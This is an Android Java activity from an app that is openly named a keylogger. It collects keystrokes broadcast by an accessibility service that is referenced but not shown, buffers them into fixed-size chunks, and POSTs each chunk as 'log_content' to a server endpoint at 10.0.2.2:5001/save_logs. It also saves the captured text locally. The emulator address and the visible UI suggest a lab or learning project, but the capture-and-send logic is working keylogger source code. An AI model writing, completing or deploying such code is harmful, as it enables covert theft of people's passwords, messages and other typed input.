package com.example.keylogger;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.localbroadcastmanager.content.LocalBroadcastManager;

import com.android.volley.Request;
import com.android.volley.RequestQueue;
import com.android.volley.toolbox.JsonObjectRequest;
import com.android.volley.toolbox.Volley;

import org.json.JSONException;
import org.json.JSONObject;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MainActivity";
    private EditText inputEditText;
    private TextView outputTextView;
    private Button startButton;
    private Button stopButton;
    private boolean isLogging = false;
    private int characterLimit = 10, characterCount = 0;
    private final StringBuilder capturedText = new StringBuilder();
    // Removed direct JDBC usage; we will use HTTP API instead
    private SharedPreferences localStorage;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        inputEditText = findViewById(R.id.keysInput);
        outputTextView = findViewById(R.id.logTextView);
        startButton = findViewById(R.id.startButton);
        stopButton = findViewById(R.id.stopButton);
        Button saveButton = findViewById(R.id.saveButton);
        Button checkDbButton = findViewById(R.id.checkDbButton);

        // Initialize local storage
        localStorage = getSharedPreferences("KeyloggerLocalStorage", MODE_PRIVATE);
        
        startButton.setOnClickListener(v -> startLogging());
        stopButton.setOnClickListener(v -> stopLogging());
        saveButton.setOnClickListener(v -> saveToLocalOnly());
        checkDbButton.setOnClickListener(v -> checkDatabaseConnection());

        LocalBroadcastManager.getInstance(this).registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                String key = intent.getStringExtra("key");
                if (key != null) {
                    addToBuffer(key);
                }
            }
        }, new IntentFilter("KEY_CAPTURED"));
    }

    @Override
    protected void onStart() {
        super.onStart();
        // Register the receiver to listen for key events
        IntentFilter filter = new IntentFilter("KEY_CAPTURED");
        LocalBroadcastManager.getInstance(this).registerReceiver(keyReceiver, filter);
    }

    @Override
    protected void onStop() {
        super.onStop();
        // Unregister the receiver
        LocalBroadcastManager.getInstance(this).unregisterReceiver(keyReceiver);
    }

    private void startLogging() {
        isLogging = true;
        startButton.setEnabled(false);
        stopButton.setEnabled(true);
        
        // Clear previous captured text
        capturedText.setLength(0);
        characterCount = 0;
        outputTextView.setText("Waiting for " + characterLimit + " characters...\n");

        try {
            characterLimit = Integer.parseInt(inputEditText.getText().toString().trim());
            if (characterLimit <= 0) throw new NumberFormatException();
        } catch (NumberFormatException e) {
            characterLimit = 10; // Default to 10 if invalid input
            inputEditText.setText(String.valueOf(characterLimit));
        }

        Log.d(TAG, "Logging started with character limit: " + characterLimit);

        // Save character limit to SharedPreferences for accessibility service
        SharedPreferences sharedPreferences = getSharedPreferences("KeyloggerPrefs", MODE_PRIVATE);
        SharedPreferences.Editor editor = sharedPreferences.edit();
        editor.putInt("characterLimit", characterLimit);
        editor.apply();

        Log.d(TAG, "Logging started with character limit: " + characterLimit);
    }


    private void stopLogging() {
        isLogging = false;
        startButton.setEnabled(true);
        stopButton.setEnabled(false);
    }

    private void addToBuffer(String text) {
        if (!isLogging) return;

        // Add each character to the captured text
        for (char c : text.toCharArray()) {
            if (characterCount < characterLimit) {
                capturedText.append(c);
                characterCount++;
            }
        }

        // If we've reached the character limit, send this chunk automatically
        if (characterCount >= characterLimit) {
            final String chunk = capturedText.toString();
            displayChunkSent(chunk);
            sendChunkToServer(chunk);
            // reset for next chunk
            capturedText.setLength(0);
            characterCount = 0;
        }
    }


    private void displayChunkSent(String chunk) {
        runOnUiThread(() -> {
            outputTextView.append("Sent (" + chunk.length() + "): " + chunk + "\n");
        });
    }



    private final BroadcastReceiver keyReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            if ("KEY_CAPTURED".equals(intent.getAction())) {
                String capturedKey = intent.getStringExtra("key");
                if (capturedKey != null) {
                    addToBuffer(capturedKey);
                }
            }
        }
    };



    private void sendChunkToServer(String chunk) {
        if (chunk == null || chunk.isEmpty()) return;
        String url = "http://10.0.2.2:5001/save_logs"; // Emulator -> host
        JSONObject jsonObject = new JSONObject();
        try {
            jsonObject.put("log_content", chunk);
        } catch (JSONException e) {
            Log.e(TAG, "Failed to create JSON object for log content");
            return;
        }

        JsonObjectRequest request = new JsonObjectRequest(Request.Method.POST, url, jsonObject,
                response -> Log.d(TAG, "Chunk sent successfully"),
                error -> Log.e(TAG, "Error sending chunk: " + error.getMessage()));
        Volley.newRequestQueue(this).add(request);
    }

    // Save button now stores whatever is in the TextView locally only
    private void saveToLocalOnly() {
        String text = outputTextView.getText().toString();
        if (text.isEmpty()) {
            Toast.makeText(this, "Nothing to save", Toast.LENGTH_SHORT).show();
            return;
        }
        saveToLocalStorage(text);
        Toast.makeText(this, "Saved locally", Toast.LENGTH_SHORT).show();
    }

    private void saveToLocalStorage(String text) {
        try {
            SharedPreferences.Editor editor = localStorage.edit();
            String timestamp = String.valueOf(System.currentTimeMillis());
            editor.putString("captured_text_" + timestamp, text);
            editor.putString("last_captured_text", text);
            editor.apply();
            Log.d(TAG, "Text saved to local storage: " + text);
        } catch (Exception e) {
            Log.e(TAG, "Error saving to local storage", e);
        }
    }

    private void clearCapturedText() {
        capturedText.setLength(0);
        characterCount = 0;
        outputTextView.setText("Text cleared. Ready for new capture.\n");
    }

    private void clearTextBox() {
        outputTextView.setText("");
    }

    // Method to retrieve the last saved text from local storage
    private String getLastSavedText() {
        return localStorage.getString("last_captured_text", "");
    }

    private void checkDatabaseConnection() {
        String url = "http://10.0.2.2:5001/check_db"; // Emulator -> host
        JsonObjectRequest request = new JsonObjectRequest(Request.Method.GET, url, null,
                response -> {
                    try {
                        boolean success = response.getBoolean("success");
                        String message = response.getString("message");
                        if (success) {
                            Toast.makeText(this, "Database connected: " + message, Toast.LENGTH_SHORT).show();
                            Log.d(TAG, "Database connected: " + message);
                        } else {
                            Toast.makeText(this, "Database not connected: " + message, Toast.LENGTH_SHORT).show();
                            Log.d(TAG, "Database not connected: " + message);
                        }
                    } catch (JSONException e) {
                        Log.e(TAG, "Error parsing response", e);
                        Toast.makeText(this, "Error parsing response", Toast.LENGTH_SHORT).show();
                    }
                },
                error -> {
                    Log.e(TAG, "Error checking database: " + error.getMessage());
                    Toast.makeText(this, "Error checking database", Toast.LENGTH_SHORT).show();
                });

        RequestQueue queue = Volley.newRequestQueue(this);
        queue.add(request);
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
    }
}

